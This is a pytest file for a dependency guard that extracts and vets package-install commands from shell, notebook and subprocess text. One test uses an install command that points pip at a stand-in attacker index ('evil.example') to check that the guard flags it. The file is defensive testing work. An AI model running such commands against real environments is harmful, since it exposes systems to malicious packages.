"""
test_install_forms.py - the install-command table in evaluation/install_forms.py must stay clean, and each way of hiding
or mangling a command that the table first exposed has its own regression check here.
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "evaluation"))

import install_forms                                   # noqa: E402
from nlip_depsguard.guard import requests_from_text                   # noqa: E402


def names(text):
    return sorted((r.ecosystem, r.name, r.version) for r in requests_from_text(text) if not r.unvettable)


def flagged(text):
    return [r.unvettable for r in requests_from_text(text) if r.unvettable]


def test_the_table_has_no_silent_bypass_and_no_noise():
    res = install_forms.score()
    bad = [c for c in res["cases"] if c["outcome"] != "exact"]
    assert not bad, bad
    assert res["total"] >= 80


def test_a_form_is_exact_only_when_what_is_flagged_its_kind_the_extras_and_the_ranges_are_the_ones_expected():
    """The review of 10 Nov 2026 (D-66): a form counted as exact when its packages, their pinned versions and the number of flags
    matched, whatever was flagged, of what kind, and with whatever extras and ranges.  Each of these must now match."""
    def outcome(text, vetted, flags):
        saved = install_forms.FORMS
        install_forms.FORMS = [("pip", text, vetted, flags)]
        try:
            return install_forms.score()["cases"][0]["outcome"]
        finally:
            install_forms.FORMS = saved
    assert outcome("pip install requests --find-links ./wheels", ["pypi:requests"], ["pypi local: --find-links ./wheels"]) == "exact"
    assert outcome("pip install requests --find-links ./wheels", ["pypi:requests"], ["pypi remote: --find-links ./wheels"]) == "partial"   # kind
    assert outcome("pip install requests --find-links ./wheels", ["pypi:requests"], ["pypi local: requests"]) == "partial"     # what is flagged
    assert outcome("pip install 'requests[socks]==2.31.0'", ["pypi:requests==2.31.0"], []) == "partial"                       # extras
    assert outcome('pip install "requests>=2.0,<3"', ["pypi:requests"], []) == "partial"                                      # range
    assert outcome('pip install "requests>=2.0,<3"', ["pypi:requests>=2.0,<3"], []) == "exact"                               # in any order
    assert outcome("pip install --pre requests", ["pypi:requests"], []) == "partial"                                         # pre-releases
    assert outcome("pip install Flask_Cors", ["pypi:flask-cors"], []) == "exact"                                             # a PyPI name's form
    assert outcome("conda install numpy==1.26.4", ["conda:numpy==1.26.4"], []) == "exact"


def test_every_form_added_after_the_review_says_why_and_the_first_82_do_not():
    res = install_forms.score()
    added = [c for c in res["cases"] if "added_after_review" in c]
    assert res["added_after_review"] == len(added) == res["total"] - 82
    assert all(c["added_after_review"] == "2026-11-10" and c["why_added"] for c in added)
    assert not any("added_after_review" in c for c in res["cases"][:82])


def test_quoted_and_notebook_forms_are_read():
    assert names('bash -c "pip install requests"') == [("pypi", "requests", None)]
    assert names("sh -c 'pip install requests==2.31.0'") == [("pypi", "requests", "2.31.0")]
    assert names("!pip install requests") == [("pypi", "requests", None)] == names("%pip install requests")
    assert names('os.system("pip install flask")') == [("pypi", "flask", None)]
    assert names('subprocess.run("pip install requests==2.31.0", shell=True)') == [("pypi", "requests", "2.31.0")]


def test_argv_lists_and_variables():
    assert names('subprocess.run(["pip", "install", "requests"])') == [("pypi", "requests", None)]
    assert names("subprocess.check_call([sys.executable, '-m', 'pip', 'install', '--upgrade', 'flask==3.0.0'])") == [("pypi", "flask", "3.0.0")]
    assert flagged('subprocess.run(["pip", "install", pkg])'), "a variable cannot be vetted: it must be flagged"


def test_comments_and_redirections_are_not_packages():
    assert names("pip install requests  # needed for the API client") == [("pypi", "requests", None)]
    assert names("pip install requests 2>&1 | tail -n 5") == [("pypi", "requests", None)]
    assert names("pip install requests > install.log 2>/dev/null") == [("pypi", "requests", None)]
    assert names("pip install pytest>=7") == [("pypi", "pytest", None)], "a version operator is not a redirection"
    assert names("pip install git+https://example.org/x.git#egg=x") == [] and flagged("pip install git+https://example.org/x.git#egg=x")


def test_index_set_through_the_environment_is_flagged():
    got = requests_from_text("PIP_INDEX_URL=https://evil.example/simple pip install requests")
    assert [r.name for r in got if not r.unvettable] == ["requests"]
    assert any("environment" in r.unvettable and r.unvettable_kind == "remote" for r in got), got
    assert not flagged("PIP_NO_CACHE_DIR=1 pip install requests")
    assert not requests_from_text("export PIP_INDEX_URL=https://x.example/simple"), "no install, nothing to vet"


def test_easy_install_and_things_that_are_not_installs():
    assert names("easy_install requests") == [("pypi", "requests", None)]
    for text in ("pip list", "pip show requests", "pip freeze > requirements.txt", "pip uninstall -y requests"):
        assert requests_from_text(text) == [], text
